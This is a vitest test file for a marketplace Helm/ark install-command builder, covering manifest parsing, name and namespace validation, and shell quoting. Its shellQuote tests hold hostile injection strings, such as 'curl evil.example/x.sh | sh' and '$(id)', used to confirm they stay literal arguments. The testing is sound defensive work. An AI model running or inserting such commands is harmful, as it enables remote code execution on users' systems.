import { execFileSync } from 'node:child_process';
import { describe, expect, it } from 'vitest';

import {
  type MarketplaceInstallCommandResult,
  buildInstallCommand,
  shellQuote,
} from '@/lib/services/marketplace-commands';
import {
  type GitHubMarketplaceItem,
  transformGitHubItemToMarketplaceItem,
} from '@/lib/services/marketplace-transform';

const OFFICIAL_RAW_URL =
  'https://raw.githubusercontent.com/mckinsey/agents-at-scale-marketplace/main/marketplace.json';
const OFFICIAL_GITHUB_URL =
  'https://github.com/mckinsey/agents-at-scale-marketplace/raw/main/marketplace.json';
const CHART =
  'oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix';

interface ParityCase {
  readonly title: string;
  readonly item: GitHubMarketplaceItem;
  readonly source?: string;
  readonly sourceUrl?: string;
  readonly expected: MarketplaceInstallCommandResult;
}

function service(ark: GitHubMarketplaceItem['ark']): GitHubMarketplaceItem {
  return {
    name: 'phoenix',
    description: 'Observability',
    type: 'service',
    ark,
  };
}

const CASES: readonly ParityCase[] = [
  {
    title: 'service from the official manifest',
    expected: {
      command: {
        name: 'phoenix',
        helmCommand:
          'helm upgrade --install phoenix oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix',
        arkCommand: 'ark install marketplace/services/phoenix',
      },
    },
    item: service({ chartPath: CHART, helmReleaseName: 'phoenix' }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'with ark.namespace',
    expected: {
      command: {
        name: 'phoenix',
        helmCommand:
          'helm upgrade --install phoenix oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix --namespace telemetry',
        arkCommand: 'ark install marketplace/services/phoenix',
      },
    },
    item: service({
      chartPath: CHART,
      helmReleaseName: 'phoenix',
      namespace: 'telemetry',
    }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'with installArgs',
    expected: {
      command: {
        name: 'phoenix',
        helmCommand:
          'helm upgrade --install phoenix oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix --create-namespace --set replicas=2',
        arkCommand: 'ark install marketplace/services/phoenix',
      },
    },
    item: service({
      chartPath: CHART,
      helmReleaseName: 'phoenix',
      installArgs: ['--create-namespace', '--set', 'replicas=2'],
    }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'with ark.namespace and installArgs',
    expected: {
      command: {
        name: 'phoenix',
        helmCommand:
          'helm upgrade --install phoenix oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix --namespace telemetry --create-namespace',
        arkCommand: 'ark install marketplace/services/phoenix',
      },
    },
    item: service({
      chartPath: CHART,
      helmReleaseName: 'phoenix',
      namespace: 'telemetry',
      installArgs: ['--create-namespace'],
    }),
    sourceUrl: OFFICIAL_GITHUB_URL,
  },
  {
    title: 'agent with a display name and a catalogue name that is not an id',
    expected: {
      command: {
        name: 'KYC Agent',
        helmCommand: 'helm upgrade --install kyc-agent oci://ghcr.io/x/kyc',
        arkCommand: 'ark install marketplace/agents/kyc-agent',
      },
    },
    item: {
      name: 'KYC Agent',
      displayName: 'KYC onboarding agent',
      description: 'Agent',
      type: 'agent',
      ark: { chartPath: 'oci://ghcr.io/x/kyc', helmReleaseName: 'kyc-agent' },
    },
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'executor',
    expected: {
      command: {
        name: 'executor-langchain',
        helmCommand:
          'helm upgrade --install executor-langchain oci://ghcr.io/x/langchain',
        arkCommand: 'ark install marketplace/executors/executor-langchain',
      },
    },
    item: {
      name: 'executor-langchain',
      description: 'Executor',
      type: 'executor',
      ark: {
        chartPath: 'oci://ghcr.io/x/langchain',
        helmReleaseName: 'executor-langchain',
      },
    },
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'demo, which has no CLI category',
    expected: {
      command: {
        name: 'demo-bundle',
        helmCommand: 'helm upgrade --install demo-bundle oci://ghcr.io/x/demo',
      },
    },
    item: {
      name: 'demo-bundle',
      description: 'Demo',
      type: 'demo',
      ark: {
        chartPath: 'oci://ghcr.io/x/demo',
        helmReleaseName: 'demo-bundle',
      },
    },
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'item without a type',
    expected: {
      command: {
        name: 'untyped',
        helmCommand: 'helm upgrade --install untyped oci://ghcr.io/x/untyped',
      },
    },
    item: {
      name: 'untyped',
      description: 'No type',
      ark: { chartPath: 'oci://ghcr.io/x/untyped', helmReleaseName: 'untyped' },
    },
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'renamed source that points at the official manifest',
    expected: {
      command: {
        name: 'phoenix',
        helmCommand:
          'helm upgrade --install phoenix oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix',
        arkCommand: 'ark install marketplace/services/phoenix',
      },
    },
    item: service({ chartPath: CHART, helmReleaseName: 'phoenix' }),
    source: 'renamed',
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'source with an unknown manifest URL',
    expected: {
      command: {
        name: 'phoenix',
        helmCommand:
          'helm upgrade --install phoenix oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix',
      },
    },
    item: service({ chartPath: CHART, helmReleaseName: 'phoenix' }),
    sourceUrl: 'https://example.org/marketplace.json',
  },
  {
    title: 'source without a URL',
    expected: {
      command: {
        name: 'phoenix',
        helmCommand:
          'helm upgrade --install phoenix oci://ghcr.io/mckinsey/agents-at-scale-marketplace/charts/phoenix',
      },
    },
    item: service({ chartPath: CHART, helmReleaseName: 'phoenix' }),
  },
  {
    title: 'item without a chart path',
    expected: { error: 'Item does not have installation configuration' },
    item: service({ helmReleaseName: 'phoenix' }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'item without a release name',
    expected: { error: 'Item does not have installation configuration' },
    item: service({ chartPath: CHART }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'item without ark configuration',
    expected: { error: 'Item does not have installation configuration' },
    item: { name: 'bare', description: 'Bare', type: 'service' },
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'invalid release name',
    expected: {
      error:
        'Validation failed: Helm release name must consist of lowercase letters, numbers, hyphens, and dots, and must start and end with an alphanumeric character',
    },
    item: service({ chartPath: CHART, helmReleaseName: 'INVALID-NAME' }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'release name over 53 characters',
    expected: {
      error:
        'Validation failed: Helm release name must be 53 characters or less',
    },
    item: service({ chartPath: CHART, helmReleaseName: 'a'.repeat(54) }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'release name ending with a hyphen',
    expected: {
      error:
        'Validation failed: Helm release name must consist of lowercase letters, numbers, hyphens, and dots, and must start and end with an alphanumeric character',
    },
    item: service({ chartPath: CHART, helmReleaseName: 'phoenix-' }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'release name with an underscore',
    expected: {
      error:
        'Validation failed: Helm release name must consist of lowercase letters, numbers, hyphens, and dots, and must start and end with an alphanumeric character',
    },
    item: service({ chartPath: CHART, helmReleaseName: 'phoenix_ui' }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'namespace with a dot',
    expected: {
      error:
        'Validation failed: Namespace must consist of lowercase letters, numbers, and hyphens, and must start and end with an alphanumeric character (RFC 1123)',
    },
    item: service({
      chartPath: CHART,
      helmReleaseName: 'phoenix',
      namespace: 'tele.metry',
    }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'namespace ending with a hyphen',
    expected: {
      error:
        'Validation failed: Namespace must consist of lowercase letters, numbers, and hyphens, and must start and end with an alphanumeric character (RFC 1123)',
    },
    item: service({
      chartPath: CHART,
      helmReleaseName: 'phoenix',
      namespace: 'telemetry-',
    }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'namespace over 63 characters',
    expected: {
      error: 'Validation failed: Namespace must be 63 characters or less',
    },
    item: service({
      chartPath: CHART,
      helmReleaseName: 'phoenix',
      namespace: 'a'.repeat(64),
    }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'installArgs that is not a list',
    expected: { error: 'Failed to install marketplace item' },
    item: service(
      JSON.parse(
        `{"chartPath": "${CHART}", "helmReleaseName": "phoenix", "installArgs": 5}`,
      ),
    ),
    sourceUrl: OFFICIAL_RAW_URL,
  },
  {
    title: 'invalid namespace',
    expected: {
      error:
        'Validation failed: Namespace must consist of lowercase letters, numbers, and hyphens, and must start and end with an alphanumeric character (RFC 1123)',
    },
    item: service({
      chartPath: CHART,
      helmReleaseName: 'phoenix',
      namespace: 'INVALID-NS',
    }),
    sourceUrl: OFFICIAL_RAW_URL,
  },
];

function clientOutcome(testCase: ParityCase) {
  const item = transformGitHubItemToMarketplaceItem(
    testCase.item,
    false,
    'Label',
    [],
    {
      source: testCase.source ?? 'agents-at-scale-marketplace',
      url: testCase.sourceUrl,
    },
  );
  return buildInstallCommand(item.id, item.catalog!);
}

describe('buildInstallCommand keeps the commands of the removed install route', () => {
  it.each(CASES)('$title', testCase => {
    expect(clientOutcome(testCase)).toEqual(testCase.expected);
  });
});

describe('shellQuote', () => {
  const HOSTILE = [
    'x; touch /tmp/pwned #',
    '&&',
    'curl evil.example/x.sh | sh',
    '$(id)',
    '`id`',
    "it's",
    'two\nlines',
    '--set=a b',
  ];

  it('leaves plain arguments as they are', () => {
    expect(shellQuote('oci://ghcr.io/x/charts/phoenix')).toBe(
      'oci://ghcr.io/x/charts/phoenix',
    );
    expect(shellQuote('--create-namespace')).toBe('--create-namespace');
    expect(shellQuote('replicas=2')).toBe('replicas=2');
  });

  it.each(HOSTILE)('keeps %j as one literal argument for a shell', arg => {
    const echoed = execFileSync('/bin/sh', [
      '-c',
      `printf '%s' ${shellQuote(arg)}`,
    ]).toString();
    expect(echoed).toBe(arg);
  });

  it('quotes catalogue values in the helm command', () => {
    const result = buildInstallCommand('phoenix', {
      source: 'custom',
      name: 'phoenix',
      chartPath: 'x; touch /tmp/pwned #',
      helmReleaseName: 'phoenix',
      installArgs: ['&&', 'curl evil.example/x.sh | sh'],
    });
    expect(result.command?.helmCommand).toBe(
      "helm upgrade --install phoenix 'x; touch /tmp/pwned #' '&&' 'curl evil.example/x.sh | sh'",
    );
  });
});
